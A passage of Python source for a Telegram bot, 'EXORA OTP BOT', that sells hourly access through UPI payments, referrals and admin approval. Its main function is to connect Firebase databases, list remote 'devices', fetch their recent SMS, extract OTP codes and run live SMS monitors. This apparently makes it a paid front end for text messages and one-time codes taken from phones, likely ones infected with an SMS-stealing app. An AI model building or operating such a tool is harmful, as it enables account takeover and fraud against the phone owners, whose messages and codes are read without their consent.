                "𝗔𝗽𝗽𝗿𝗼𝘃𝗮𝗹 𝗸𝗲 𝗯𝗮𝗮𝗱 𝗮𝗰𝗰𝗲𝘀𝘀 𝘁𝘂𝗿𝗮𝗻𝘁 𝗮𝗰𝘁𝗶𝘃𝗮𝘁𝗲 𝗵𝗼𝗴𝗮!"),
            parse_mode="HTML")
        admin_caption = (
            f"💳 *New Payment Request*\n\n"
            f"🆔 `{payment_id}`\n"
            f"👤 User: [{update.effective_user.first_name or 'User'}](tg://user?id={uid})\n"
            f"🆔 User ID: `{uid}`\n"
            f"📦 Plan: *{pending['label']}*\n"
            f"⏳ Hours: `{pending['hours']}`\n"
            f"💰 Amount: `₹{pending['price']}`"
        )
        kb = InlineKeyboardMarkup([
            [
                styled_button("✅ Approve", f"pay_approve:{payment_id}", "success"),
                styled_button("❌ Reject", f"pay_reject:{payment_id}", "danger"),
            ]
        ])
        for admin_id in ADMIN_IDS:
            try:
                await context.bot.send_photo(
                    chat_id=admin_id, photo=file_id,
                    caption=admin_caption, parse_mode="Markdown",
                    reply_markup=kb)
            except Exception as e:
                logger.warning("admin payment notify failed: %s", e)
        return


async def text_router(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if context.user_data.get("admin_action"):
        await admin_text_input(update, context)
    elif "force_join_captcha" in context.user_data:
        await captcha_input(update, context)


# ============================================================
# ADMIN CALLBACK
# ============================================================
async def admin_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    global global_fb_list, maintenance_mode, captcha_enabled, _last_refresh_time
    q = update.callback_query
    uid = q.from_user.id
    if uid not in ADMIN_IDS:
        await q.answer("Admin only.", show_alert=True)
        return
    await q.answer()
    data = q.data

    if not (data == "admin_manage_fb"
            or data.startswith("admin_fb_refresh:")
            or data.startswith("admin_fb_info:")
            or data.startswith("admin_fb_delete:")
            or data.startswith("admin_fb_del_")):
        _stop_admin_panel_live_task(uid)

    if data == "admin_panel_open":
        _stop_admin_panel_live_task(uid)
        await q.edit_message_text(
            "👑 *ADMIN PANEL*\n\nSelect an action:",
            parse_mode="Markdown", reply_markup=admin_panel_kb())
        return

    if data == "admin_users":
        await q.edit_message_text("👥 *User Management*", parse_mode="Markdown",
                                  reply_markup=admin_users_kb())
        return

    if data == "admin_user_stats":
        s = await db_get_stats()
        await q.edit_message_text(
            "📊 *User Statistics*\n\n"
            f"👥 Total: `{s['total']}`\n"
            f"🟢 Active: `{s['active']}`\n"
            f"🚫 Banned: `{s['banned']}`\n"
            f"🎁 Trial Used: `{s['trial_used']}`\n"
            f"💎 Premium Active: `{s['premium_active']}`",
            parse_mode="Markdown", reply_markup=admin_users_kb())
        return

    if data == "admin_user_search":
        context.user_data["admin_action"] = "user_search"
        await q.edit_message_text("🔍 Send Telegram ID or @username:",
                                  reply_markup=admin_users_kb())
        return

    if data == "admin_user_ban":
        context.user_data["admin_action"] = "user_ban"
        await q.edit_message_text("🚫 Send Telegram ID to ban:",
                                  reply_markup=admin_users_kb())
        return

    if data == "admin_user_unban":
        context.user_data["admin_action"] = "user_unban"
        await q.edit_message_text("✅ Send Telegram ID to unban:",
                                  reply_markup=admin_users_kb())
        return

    if data == "admin_user_premium":
        context.user_data["admin_action"] = "user_premium"
        await q.edit_message_text(
            "💎 Send: `<telegram_id> <hours>`", parse_mode="Markdown",
            reply_markup=admin_users_kb())
        return

    if data == "admin_user_revoke":
        context.user_data["admin_action"] = "user_revoke"
        await q.edit_message_text("🗑 Send Telegram ID to remove premium:",
                                  reply_markup=admin_users_kb())
        return

    if data == "admin_broadcast_db":
        context.user_data["admin_action"] = "broadcast_db"
        await q.edit_message_text("📢 Send broadcast message (DB users):",
                                  reply_markup=admin_users_kb())
        return

    if data == "admin_gift_access":
        await q.edit_message_text(
            "🎁 *Gift Access*\n\n"
            "👤 *Single User* — ek user ko hours do\n"
            "👥 *All Users* — sabhi users ko same hours do",
            parse_mode="Markdown", reply_markup=admin_gift_kb())
        return

    if data == "admin_gift_single":
        context.user_data["admin_action"] = "gift_single"
        await q.edit_message_text(
            "👤 Send: `<user_id> <hours>`", parse_mode="Markdown",
            reply_markup=admin_gift_kb())
        return

    if data == "admin_gift_all":
        context.user_data["admin_action"] = "gift_all"
        await q.edit_message_text("👥 Send hours (e.g. `5`)",
                                  parse_mode="Markdown", reply_markup=admin_gift_kb())
        return

    if data == "admin_plans":
        plans = BOT_SETTINGS.get("plans", DEFAULT_PLANS)
        lines = ["💰 *Pricing Plans*\n"]
        for key, p in plans.items():
            lines.append(f"• *{p['label']}* — ₹{p['price']} ({p['hours']}h)")
        await q.edit_message_text(
            "\n".join(lines) + "\n\nTap a plan to edit or delete:",
            parse_mode="Markdown", reply_markup=admin_plans_kb())
        return

    if data == "admin_plan_add":
        context.user_data["admin_action"] = "plan_add_hours"
        context.user_data.pop("editing_plan_key", None)
        await q.edit_message_text(
            "➕ *Add New Plan*\n\n"
            "Step 1: Kitne *Hours* ka plan hai?\n"
            "Example: `3` (ya `24`)",
            parse_mode="Markdown", reply_markup=admin_back_kb())
        return

    if data.startswith("admin_plan_edit:"):
        key = data.split(":", 1)[1]
        plans = BOT_SETTINGS.get("plans", {})
        plan = plans.get(key)
        if not plan:
            await q.answer("Invalid plan.", show_alert=True)
            return
        context.user_data["editing_plan_key"] = key
        context.user_data["admin_action"] = "plan_add_hours"
        await q.edit_message_text(
            f"✏️ *Edit Plan: {key}*\n\n"
            f"Current: {plan['label']} — ₹{plan['price']} ({plan['hours']}h)\n\n"
            f"Step 1: Naye *Hours* bhejein (e.g. `3`)",
            parse_mode="Markdown", reply_markup=admin_back_kb())
        return

    if data.startswith("admin_plan_del_confirm:"):
        key = data.split(":", 1)[1]
        plans = BOT_SETTINGS.get("plans", {})
        plan = plans.get(key)
        if not plan:
            await q.answer("Invalid plan.", show_alert=True)
            return
        await q.edit_message_text(
            f"⚠️ *Delete plan {plan['label']} (₹{plan['price']})?*\n\n"
            "Pakka delete karna hai?",
            parse_mode="Markdown",
            reply_markup=admin_plan_delete_confirm_kb(key))
        return

    if data.startswith("admin_plan_del_yes:"):
        key = data.split(":", 1)[1]
        plans = BOT_SETTINGS.get("plans", {})
        if key in plans:
            plans.pop(key)
            _save_settings()
        await q.edit_message_text(
            f"🗑 Plan deleted: `{key}`",
            parse_mode="Markdown", reply_markup=admin_plans_kb())
        return

    if data == "admin_set_upi":
        context.user_data["admin_action"] = "set_upi"
        current = BOT_SETTINGS.get("upi_id", "") or "Not set"
        await q.edit_message_text(
            f"💳 *Set UPI*\n\nCurrent: `{current}`\n\nSend new UPI ID:",
            parse_mode="Markdown", reply_markup=admin_back_kb())
        return

    if data == "admin_set_qr":
        context.user_data["admin_action"] = "set_qr"
        await q.edit_message_text(
            "📸 *Set QR Code*\n\nSend QR code photo:",
            parse_mode="Markdown", reply_markup=admin_back_kb())
        return

    if data == "admin_set_otp_group":
        context.user_data["admin_action"] = "set_otp_group"
        current = BOT_SETTINGS.get("otp_group_id", "") or "Not set"
        await q.edit_message_text(
            f"📢 *OTP Group*\n\nCurrent: `{current}`\n\n"
            "Send group ID (e.g. `-1001234567890`) or `@username`\n\n"
            "⚠️ Bot ko group me admin banana zaroori hai!",
            parse_mode="Markdown", reply_markup=admin_back_kb())
        return

    if data == "admin_toggle_maintenance":
        maintenance_mode = not maintenance_mode
        _save_maintenance_mode()
        await q.edit_message_text(
            "🟠 Maintenance ON" if maintenance_mode else "🟢 Bot ON",
            reply_markup=admin_panel_kb())
        return

    if data == "admin_toggle_captcha":
        captcha_enabled = not captcha_enabled
        _save_captcha_enabled()
        await q.edit_message_text(
            f"🔐 Captcha: {'ON' if captcha_enabled else 'OFF'}",
            reply_markup=admin_panel_kb())
        return

    if data == "admin_back":
        context.user_data.pop("admin_action", None)
        await q.edit_message_text(
            "👑 *ADMIN PANEL*\n\nSelect an action:",
            parse_mode="Markdown", reply_markup=admin_panel_kb())
        return

    if data == "admin_stats":
        s = await db_get_stats()
        await q.edit_message_text(
            "📊 *Bot Statistics*\n\n"
            f"👥 Total Users: `{s['total']}`\n"
            f"🟢 Active: `{s['active']}`\n"
            f"🚫 Banned: `{s['banned']}`\n"
            f"🎁 Trial Used: `{s['trial_used']}`\n"
            f"💎 Premium Active: `{s['premium_active']}`\n"
            f"🔗 Firebases: `{len(global_fb_list)}`\n"
            f"🔗 Force-join: `{len(REQUIRED_CHANNELS)}`\n"
            f"📨 Active monitors: `{len(sms_monitor_tasks)}`",
            parse_mode="Markdown", reply_markup=admin_back_kb())
        return

    if data == "admin_add_firebase":
        if len(global_fb_list) >= MAX_FIREBASES:
            await q.answer(f"Max {MAX_FIREBASES} Firebase.", show_alert=True)
            return
        context.user_data["admin_action"] = "add_firebase"
        await q.edit_message_text(
            "➕ Send Firebase URL:", reply_markup=admin_back_kb())
        return

    if data == "admin_manage_fb":
        text = _build_admin_fb_text()
        await q.edit_message_text(text, parse_mode="Markdown",
                                  reply_markup=admin_firebases_kb())
        await _start_admin_panel_live_task(
            context.bot, uid, q.message.chat_id, q.message.message_id)
        return

    if data.startswith("admin_fb_del_confirm:"):
        try:
            idx = int(data.split(":", 1)[1])
            if idx < 0 or idx >= len(global_fb_list):
                await q.answer("Invalid.", show_alert=True)
                return
            url, tag = global_fb_list[idx]
            await q.edit_message_text(
                f"⚠️ *Delete {tag}?*\n\n`{url}`\n\nPakka delete karna hai?",
                parse_mode="Markdown",
                reply_markup=admin_fb_delete_confirm_kb(idx))
        except Exception:
            pass
        return

    if data.startswith("admin_fb_del_yes:"):
        try:
            idx = int(data.split(":", 1)[1])
            if idx < 0 or idx >= len(global_fb_list):
                await q.answer("Invalid.", show_alert=True)
                return
            removed = global_fb_list.pop(idx)
            _retag_global_firebases()
            _save_global_firebases()
            await q.edit_message_text(
                f"🗑 Deleted: `{removed[1]}`",
                parse_mode="Markdown", reply_markup=admin_firebases_kb())
        except Exception:
            pass
        return

    if data.startswith("admin_fb_refresh:"):
        try:
            idx = int(data.split(":", 1)[1])
            if idx < 0 or idx >= len(global_fb_list):
                await q.answer("Invalid.", show_alert=True)
                return
            await q.edit_message_text("⏳ Refreshing...")
            await refresh_global_device_cache()
            text = _build_admin_fb_text()
            await q.edit_message_text(text, parse_mode="Markdown",
                                      reply_markup=admin_firebases_kb())
            await _start_admin_panel_live_task(
                context.bot, uid, q.message.chat_id, q.message.message_id)
        except Exception as e:
            logger.error("refresh: %s", e)
        return

    if data.startswith("admin_fb_delete:"):
        idx = data.split(":", 1)[1]
        await q.edit_message_text(
            "⚠️ Pakka delete karna hai?",
            reply_markup=admin_fb_delete_confirm_kb(int(idx)))
        return

    if data.startswith("admin_fb_info:"):
        try:
            idx = int(data.split(":", 1)[1])
            url, tag = global_fb_list[idx]
            per_fb = global_device_cache.get("per_fb", {}) or {}
            counts = per_fb.get(tag) or {}
            await q.edit_message_text(
                f"📋 *{tag}*\n\n🟢 `{counts.get('online', 0)}`\n🔴 `{counts.get('offline', 0)}`",
                parse_mode="Markdown", reply_markup=admin_firebases_kb())
        except Exception:
            pass
        return

    if data == "admin_channels":
        if REQUIRED_CHANNELS:
            lines = ["📋 *Force-Join Channels*\n"]
            for i, c in enumerate(REQUIRED_CHANNELS, 1):
                lines.append(f"{i}. `{c.get('label', c.get('id'))}`")
            text = "\n".join(lines)
        else:
            text = "📋 *Force-Join Channels*\n\nNo channels."
        await q.edit_message_text(text, parse_mode="Markdown",
                                  reply_markup=admin_channels_kb())
        return

    if data == "admin_add_channel":
        context.user_data["admin_action"] = "add_channel"
        await q.edit_message_text(
            "➕ Send channel username: `@mychannel`",
            parse_mode="Markdown", reply_markup=admin_back_kb())
        return

    if data == "admin_broadcast":
        context.user_data["admin_action"] = "broadcast"
        await q.edit_message_text("📢 Send broadcast message:",
                                  reply_markup=admin_back_kb())
        return

    if data.startswith("admin_remove_channel:"):
        try:
            index = int(data.split(":", 1)[1])
            removed = REQUIRED_CHANNELS.pop(index)
            _save_required_channels()
            await q.edit_message_text(
                f"✅ Removed: `{removed.get('label')}`",
                parse_mode="Markdown", reply_markup=admin_channels_kb())
        except Exception:
            await q.answer("Invalid.", show_alert=True)
        return


# ============================================================
# MENU CALLBACK (EXACT ERA REFER UI + EXPIRED FLOW FIX)
# ============================================================
async def menu_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query
    await q.answer()

    if q.data == "force_verify":
        await force_verify_callback(update, context)
        return

    # Expired users ke liye Buy/Referral/Menu allowed (NO session/access block)
    if (q.data in ("buy_menu", "buy_upi", "refer_menu", "menu_back")
            or q.data.startswith("buy_plan:")
            or q.data.startswith("copy_link:")
            or q.data.startswith("share_link:")):
        uid = q.from_user.id
        touch_sms_monitor(uid)

        if q.data == "buy_menu":
            await _safe_edit_callback_message(
                q,
                "🛒 𝐁𝐔𝐘 𝐀𝐂𝐂𝐄𝐒𝐒\n\nPayment method choose करो:",
                parse_mode="Markdown",
                reply_markup=InlineKeyboardMarkup([
                    [styled_button("🇮🇳 ᴜᴘɪ / ɪɴʀ", "buy_upi", "success")],
                    [styled_button("« ʙᴀᴄᴋ", "menu_back", "danger")],
                ]))
            return

        if q.data == "buy_upi":
            rows = []
            for key, plan in BOT_SETTINGS.get("plans", DEFAULT_PLANS).items():
                rows.append([styled_button(
                    f"💎 {plan['label']} — ₹{plan['price']}",
                    f"buy_plan:{key}", "success")])
            rows.append([styled_button("« ʙᴀᴄᴋ", "buy_menu", "danger")])
            await _safe_edit_callback_message(
                q, "💎 𝐒𝐄𝐋𝐄𝐂𝐓 𝐏𝐋𝐀𝐍:",
                reply_markup=InlineKeyboardMarkup(rows))
            return

        if q.data.startswith("buy_plan:"):
            key = q.data.split(":", 1)[1]
            plans = BOT_SETTINGS.get("plans", DEFAULT_PLANS)
            plan = plans.get(key)
            if not plan:
                await q.answer("Invalid plan", show_alert=True)
                return
            upi = BOT_SETTINGS.get("upi_id", "") or "NOT AVAILABLE"
            qr_file_id = BOT_SETTINGS.get("qr_file_id", "")
            caption = (
                f"📦 {plan['label']}\n\n"
                f"⏳ Duration: {plan['hours']} Hours\n"
                f"💰 Amount: ₹{plan['price']}\n\n"
                "🇮🇳 UPI PAYMENT\n"
                f"💳 UPI ID: {upi}\n\n"
                "1️⃣ Payment complete करो\n"
                "2️⃣ Payment screenshot भेजो\n"
                "3️⃣ Admin approval के बाद access तुरंत activate होगा!"
            )
            context.user_data["pending_plan"] = {
                "key": key,
                "label": plan["label"],
                "hours": plan["hours"],
                "price": plan["price"],
            }
            kb = InlineKeyboardMarkup([
                [
                    styled_button("« ᴘʟᴀɴꜱ", "buy_upi", "primary"),
                    styled_button("🏠 ᴍᴇɴᴜ", "menu_back", "danger"),
                ]
            ])
            if qr_file_id:
                try:
                    await q.message.delete()
                except Exception:
                    pass
                try:
                    await context.bot.send_photo(
                        chat_id=uid, photo=qr_file_id,
                        caption=caption, parse_mode="HTML",
                        reply_markup=kb)
                except Exception:
                    await context.bot.send_message(
                        chat_id=uid, text=caption, parse_mode="HTML",
                        reply_markup=kb)
            else:
                await _safe_edit_callback_message(
                    q, caption, parse_mode="HTML", reply_markup=kb)
            return

        if q.data == "refer_menu":
            refer_link = f"https://t.me/{BOT_USERNAME}?start=ref_{uid}"
            share_url = f"https://t.me/share/url?url={refer_link}&text=Join%20OTP%20Bot"
            await _safe_edit_callback_message(
                q,
                "👥 𝐑ᴇꜰᴇʀ & 𝐄ᴀʀɴ\n\n"
                "💎 𝐇ᴀʀ 𝐒ᴜᴄᴄᴇꜱꜱꜰᴜʟ 𝐑ᴇꜰᴇʀʀᴀʟ 𝐏ᴇ +1 ʜᴏᴜʀ 𝐅ʀᴇᴇ 𝐀ᴄᴄᴇꜱꜱ!\n\n"
                f"🔗 𝐓ᴜᴍʜᴀʀᴀ 𝐑ᴇꜰᴇʀʀᴀʟ 𝐋ɪɴᴋ:\n{refer_link}\n\n"
                "📌 𝐀ᴄᴄᴇꜱꜱ ᴛᴀʙ ᴍɪʟᴇɢᴀ ᴊᴀʙ ᴅᴜꜱʀᴀ ʙᴀɴᴅᴀ\n"
                " ᴄʜᴀɴɴᴇʟꜱ ᴊᴏɪɴ ᴋᴀʀᴋᴇ ʙᴏᴛ ꜱᴛᴀʀᴛ ᴋᴀʀᴇ.",
                parse_mode="Markdown",
                reply_markup=InlineKeyboardMarkup([
                    [
                        styled_button("📋 𝐂ᴏᴘʏ 𝐌ʏ 𝐋ɪɴᴋ", f"copy_link:{refer_link}", "primary"),
                        InlineKeyboardButton("⬆️ 𝐒ʜᴀʀᴇ", url=share_url),
                    ],
                    [styled_button("« 𝐌ᴇɴᴜ", "menu_back", "danger")],
                ]))
            return

        if q.data.startswith("copy_link:"):
            link = q.data.split(":", 1)[1]
            await q.answer("✅ Link copied!", show_alert=False)
            try:
                await q.bot.send_message(
                    chat_id=uid,
                    text=f"🔗 Your Referral Link:\n<code>{link}</code>",
                    parse_mode="HTML")
            except Exception:
                pass
            return

        if q.data.startswith("share_link:"):
            link = q.data.split(":", 1)[1]
            share_url = f"https://t.me/share/url?url={link}&text=Join%20OTP%20Bot"
            await q.answer("⬆️ Opening share...", show_alert=False)
            try:
                await q.bot.send_message(
                    chat_id=uid,
                    text=f"Share this link:\n{link}",
                    reply_markup=InlineKeyboardMarkup([
                        [InlineKeyboardButton("Share", url=share_url)]])
                )
            except Exception:
                pass
            return

        if q.data == "menu_back":
            if uid not in ADMIN_IDS and not await has_access(uid):
                await _require_access(update, context, edit_target=q.message)
                return
            stop_sms_monitor(uid)
            remaining = await get_user_remaining_text(uid)
            caption = build_welcome_caption_joined(
                q.from_user.first_name or "User", uid, remaining)
            await _safe_edit_callback_message(
                q, caption, parse_mode="HTML", reply_markup=connect_inline_kb(uid))
            return

    if not await _require_access(update, context, edit_target=q.message):
        uid_check = q.from_user.id
        if uid_check in sms_monitor_state and uid_check not in ADMIN_IDS:
            stop_sms_monitor(uid_check)
        return

    uid = q.from_user.id
    touch_sms_monitor(uid)
    data = q.data
    sess = await _ensure_session(uid)

    if data == "profile_menu":
        u = await db_get_user(uid)
        remaining = await get_user_remaining_text(uid)
        ref_count = u.referral_count if u else 0
        access_ok = await has_access(uid)
        await _safe_edit_callback_message(
            q,
            "👤 𝐏𝐑𝐎𝐅𝐈𝐋𝐄\n\n"
            f"🆔 User ID: `{uid}`\n"
            f"👋 Name: {u.first_name if u else 'N/A'}\n"
            f"🔓 Access: {'🟢 Active' if access_ok else '🔴 Expired'}\n"
            f"⏳ Time left: {remaining}\n"
            f"💎 Successful referrals: {ref_count}",
            parse_mode="Markdown",
            reply_markup=InlineKeyboardMarkup([
                [styled_button("« ᴍᴇɴᴜ", "menu_back", "danger")],
            ]))
        return

    if data == "manage_firebase":
        await q.edit_message_text(
            f"🔗 *Manage Firebase*\n\nConnected: {len(sess.get('fb_list', []))}/{MAX_FIREBASES}",
            parse_mode="Markdown", reply_markup=manage_fb_kb(uid))
        return

    if data == "scan_active":
        stop_sms_monitor(uid)
        await q.edit_message_text("⏳ Scanning...")
        await scan_and_show(update, context, edit_target=q.message)
        return

    if data == "device_list":
        touch_sms_monitor(uid)
        current_device = sess.get("current_device")
        if current_device:
            await _show_device_view(q, sess, current_device)
        else:
            if not sess.get("devices"):
                await scan_and_show(update, context, edit_target=q.message)
                return
            await _show_cached_device_list(q, sess)
        return

    if data.startswith("scan_fb:"):
        stop_sms_monitor(uid)
        try:
            idx = int(data.split(":", 1)[1])
            if idx < 0 or idx >= len(sess.get("fb_list", [])):
                await q.answer("Invalid.", show_alert=True)
                return
            await q.edit_message_text("⏳ Scanning...")
            await scan_and_show(update, context, edit_target=q.message, fb_idx=idx)
        except Exception:
            pass
        return

    if data.startswith("delete_fb:"):
        try:
            idx = int(data.split(":", 1)[1])
            fb_list = sess.get("fb_list", [])
            if idx < 0 or idx >= len(fb_list):
                await q.answer("Invalid.", show_alert=True)
                return
            removed = fb_list.pop(idx)
            sess["fb_list"] = [(url, f"FB{i+1}") for i, (url, _) in enumerate(fb_list)]
            sess["devices"] = {}
            stop_sms_monitor(uid)
            await q.edit_message_text(
                f"🗑 Deleted: `{removed[1]}`",
                parse_mode="Markdown",
                reply_markup=manage_fb_kb(uid) if fb_list else connect_inline_kb(uid))
        except Exception:
            pass
        return

    if data.startswith("fbnoop:"):
        try:
            idx = int(data.split(":", 1)[1])
            fb_list = sess.get("fb_list", [])
            if 0 <= idx < len(fb_list):
                sess["active_fb_idx"] = idx
                await q.edit_message_text(f"⏳ Scanning {fb_list[idx][1]}...",
                                          parse_mode="Markdown")
                await scan_and_show(update, context, edit_target=q.message, fb_idx=idx)
        except Exception:
            pass
        return

    if data == "noop":
        await q.answer(f"Page {sess.get('device_page', 0)+1}")
        return

    if data.startswith("devpage:"):
        try:
            page = int(data.split(":", 1)[1])
            sess["device_page"] = page
            await _show_cached_device_list(q, sess)
        except Exception:
            pass
        return

    if data.startswith("dev:"):
        device_id = data.split(":", 1)[1]
        await _show_device_view(q, sess, device_id)
        return

    if data.startswith("sms_refresh:") or data.startswith("sms:"):
        device_id = data.split(":", 1)[1]
        info = sess.get("devices", {}).get(device_id, {})
        if not info:
            await q.answer("Device not found.", show_alert=True)
            return
        if data.startswith("sms_refresh:"):
            sess.setdefault("sms_last_updated", {})[device_id] = datetime.now().strftime("%I:%M %p")
        await _show_sms_safe(q, info, device_id,
                             updated_at=sess.get("sms_last_updated", {}).get(device_id))
        return

    if data.startswith("smsmon_stop:"):
        stop_sms_monitor(uid)
        device_id = data.split(":", 1)[1]
        await _show_device_view(q, sess, device_id)
        return

    if data.startswith("smsmon:"):
        device_id = data.split(":", 1)[1]
        info = sess.get("devices", {}).get(device_id, {})
        if not info:
            await q.answer("Device not found.", show_alert=True)
            return
        stop_sms_monitor(uid)
        baseline = set()
        try:
            pairs = await fetch_last_sms(
                info.get("fb_url", ""), info.get("real_cid", device_id), limit=50)
            baseline = {_msg_fingerprint(k, m) for k, m in pairs}
        except Exception:
            pass
        start_sms_monitor(
            context.bot, uid, q.message.chat_id, device_id,
            baseline_fingerprints=baseline,
            fb_url=info.get("fb_url", ""))
        await q.edit_message_text(
            "📨 *SMS Monitor Started*",
            parse_mode="Markdown", reply_markup=sms_monitor_kb(device_id))
        return


# ============================================================
# SMS VIEW
# ============================================================
async def _show_sms_safe(q, info: dict, device_id: str, updated_at: Optional[str] = None):
    fb_url = info.get("fb_url", "")
    real_cid = info.get("real_cid", device_id)
    tag = info.get("fb_tag", "?")
    if not fb_url:
        await _safe_edit_callback_message(q, "❌ Device info missing.", parse_mode="Markdown")
        return
    await _safe_edit_callback_message(q, "⏳ Fetching SMS...")
    pairs = await fetch_last_sms(fb_url, real_cid, limit=FB_MESSAGES_LIMIT)
    if not pairs:
        await _safe_edit_callback_message(
            q, f"📭 *No SMS found.*\n`{tag}` | `{real_cid}`",
            parse_mode="Markdown", reply_markup=sms_view_kb(device_id))
        return
    lines = [f"📩 LAST {len(pairs)} SMS", "",
             "━━━━━━━━━━━━━━━━━━━━━━━",
             f"🌐 Firebase: {tag}",
             f"📱 Device: {real_cid}",
             "━━━━━━━━━━━━━━━━━━━━━━━"]
    circled = ("①", "②", "③", "④", "⑤")
    for i, (ts_key, m) in enumerate(pairs, 1):
        sender = _extract_msg_sender(m)
        body = _extract_msg_body(m) or "(no body)"
        when = _extract_msg_time(m, ts_key)
        otp = _extract_otp(body)
        num = circled[i - 1] if i <= len(circled) else f"{i}."
        if i > 1:
            lines.append("━━━━━━━━━━━━━━━━━━━━━━━")
        lines.extend(["",
                      f"{num} {sender}",
                      f"⏱️ {when}",
                      "〰️〰️〰️〰️〰️〰️〰️〰️〰️〰️",
                      f"{_otp_short_message(sender, body)}"])
        if otp:
            lines.append(f"🔑 ᴏᴛᴘ: `{otp}`")
    text = "\n".join(lines)
    if len(text) > 3800:
        text = text[:3800] + "\n\n... (truncated)"
    await _safe_edit_callback_message(q, text, parse_mode="Markdown",
                                       reply_markup=sms_view_kb(device_id))


# ============================================================
# SCAN
# ============================================================
async def scan_and_show(update, context, edit_target=None, fb_idx=None):
    uid = update.effective_user.id
    sess = user_sessions.get(uid)
    if not sess or not sess.get("fb_list"):
        if edit_target:
            await edit_target.edit_text("⚠️ No Firebase connected. Send /start.")
        return
    if fb_idx is not None:
        sess["active_fb_idx"] = fb_idx
    prefetched = sess.pop("prefetched", {})
    devices_task = fetch_devices_all_firebases(
        sess["fb_list"], only_online=True, prefetched=prefetched)
    counts_task = fetch_counts_all_firebases(
        sess["fb_list"], prefetched=prefetched)
    devices, (online_count, offline_count, per_fb) = await asyncio.gather(
        devices_task, counts_task)
    online_count = len(devices)
    total_count = online_count + offline_count
    sess["devices"] = devices
    sess["device_page"] = 0
    sess["online_count"] = online_count
    sess["offline_count"] = offline_count
    sess["total_count"] = total_count
    text = (f"📞 *DEVICES INFO*\n\n"
            f"🟢 ONLINE : {online_count}\n"
            f"🔴 OFFLINE : {offline_count}\n"
            f"📊 TOTAL : {total_count}\n"
            f"🔗 Firebase: {len(sess['fb_list'])}\n\n"
            "Tap a device below.")
    markup = (device_list_kb(devices, mode="online", page=0)
              if devices else firebase_connected_kb(uid))
    if edit_target:
        await edit_target.edit_text(text, parse_mode="Markdown", reply_markup=markup)
    else:
        await update.effective_message.reply_text(
            text, parse_mode="Markdown", reply_markup=markup)


# ============================================================
# MAINTENANCE LOOP
# ============================================================
async def _maintenance_loop(bot):
    loop_count = 0
    while True:
        try:
            await asyncio.sleep(ACCESS_CHECK_INTERVAL)
            loop_count += 1
            if loop_count % max(1, CLEANUP_INTERVAL // ACCESS_CHECK_INTERVAL) == 0:
                gc.collect()
            for uid, task in list(sms_monitor_tasks.items()):
                if task.done():
                    sms_monitor_tasks.pop(uid, None)
            for uid, task in list(admin_panel_live_tasks.items()):
                if task.done():
                    admin_panel_live_tasks.pop(uid, None)
            for uid in list(sms_monitor_state.keys()):
                if uid in ADMIN_IDS:
                    continue
                if not await has_access(uid):
                    stop_sms_monitor(uid)
                    try:
                        await bot.send_message(
                            chat_id=uid,
                            text=_bold_blockquote(
                                "⛔ 𝗠𝗢𝗡𝗜𝗧𝗢𝗥 𝗦𝗧𝗢𝗣𝗣𝗘𝗗\n\n"
                                "⚠️ 𝗔𝗰𝗰𝗲𝘀𝘀 𝗲𝘅𝗽𝗶𝗿𝗲𝗱."),
                            parse_mode="HTML", reply_markup=connect_inline_kb(uid))
                    except Exception:
                        pass
        except asyncio.CancelledError:
            raise
        except Exception as e:
            logger.error("maintenance: %s", e)


# ============================================================
# SHUTDOWN / MAIN
# ============================================================
async def _post_stop(app):
    for task in list(sms_monitor_tasks.values()):
        if not task.done():
            task.cancel()
    if sms_monitor_tasks:
        await asyncio.gather(*sms_monitor_tasks.values(), return_exceptions=True)
    sms_monitor_tasks.clear()
    sms_monitor_state.clear()
    for task in list(admin_panel_live_tasks.values()):
        if not task.done():
            task.cancel()
    if admin_panel_live_tasks:
        await asyncio.gather(*admin_panel_live_tasks.values(), return_exceptions=True)
    admin_panel_live_tasks.clear()
    try:
        await engine.dispose()
    except Exception:
        pass
    logger.info("Shutdown complete.")


async def _telegram_error_handler(update: object, context: ContextTypes.DEFAULT_TYPE):
    logger.error("telegram error: %s", context.error)


async def _post_init(app):
    await init_db()
    logger.info("EXORA OTP BOT DB initialized.")
    asyncio.create_task(_maintenance_loop(app.bot))
    asyncio.create_task(_global_device_refresh_loop())


def main():
    global bot_instance
    print("=" * 60)
    print("  EXORA OTP BOT — FINAL")
    print(f"  Admin ID: {ADMIN_IDS}")
    print(f"  Database: PostgreSQL (persistent)")
    print(f"  Max Firebases: {MAX_FIREBASES}")
    print(f"  Force-join: {len(REQUIRED_CHANNELS)}")
    print(f"  Trial: {NEW_USER_FREE_MINUTES} min (one-time)")
    print(f"  Referral: 1 refer = {REFERRAL_HOURS} hour")
    print("=" * 60)

    app = Application.builder().token(BOT_TOKEN).post_init(_post_init).post_stop(_post_stop).build()
    bot_instance = app.bot

    app.add_handler(CommandHandler("start", start_cmd))
    app.add_handler(CommandHandler("admin", admin_cmd))
    app.add_handler(CallbackQueryHandler(
        admin_callback,
        pattern=r"^admin_(back|stats|channels|add_channel|add_firebase|manage_fb|broadcast|toggle_maintenance|toggle_captcha|remove_channel:\d+|fb_refresh:\d+|fb_delete:\d+|fb_info:\d+|fb_del_confirm:\d+|fb_del_yes:\d+|gift_access|gift_single|gift_all|users|user_stats|user_search|user_ban|user_unban|user_premium|user_revoke|broadcast_db|plans|plan_add|plan_edit:[a-z0-9]+|plan_del_confirm:[a-z0-9]+|plan_del_yes:[a-z0-9]+|set_upi|set_qr|set_otp_group|panel_open)$"))
    app.add_handler(CallbackQueryHandler(
        payment_decision_callback,
        pattern=r"^pay_(approve|reject):.+$"))
    app.add_handler(CallbackQueryHandler(
        menu_callback,
        pattern=r"^(force_verify|buy_menu|buy_upi|buy_plan:[a-z0-9]+|refer_menu|profile_menu|copy_link:.+|share_link:.+|manage_firebase|menu_back|scan_active|device_list|scan_fb:\d+|delete_fb:\d+|fbnoop:\d+|noop|devpage:\d+|dev:.+|sms_refresh:.+|sms:.+|smsmon_stop:.+|smsmon:.+)$"))
    app.add_handler(CallbackQueryHandler(
        generate_number_callback,
        pattern=r"^generate_number$"))
    app.add_handler(MessageHandler(
        filters.PHOTO, admin_photo_input))
    app.add_handler(MessageHandler(
        filters.TEXT & ~filters.COMMAND, text_router))

    app.add_error_handler(_telegram_error_handler)

    app.run_polling(
        allowed_updates=Update.ALL_TYPES,
        drop_pending_updates=False,
        close_loop=False,
    )


if __name__ == "__main__":
    main()
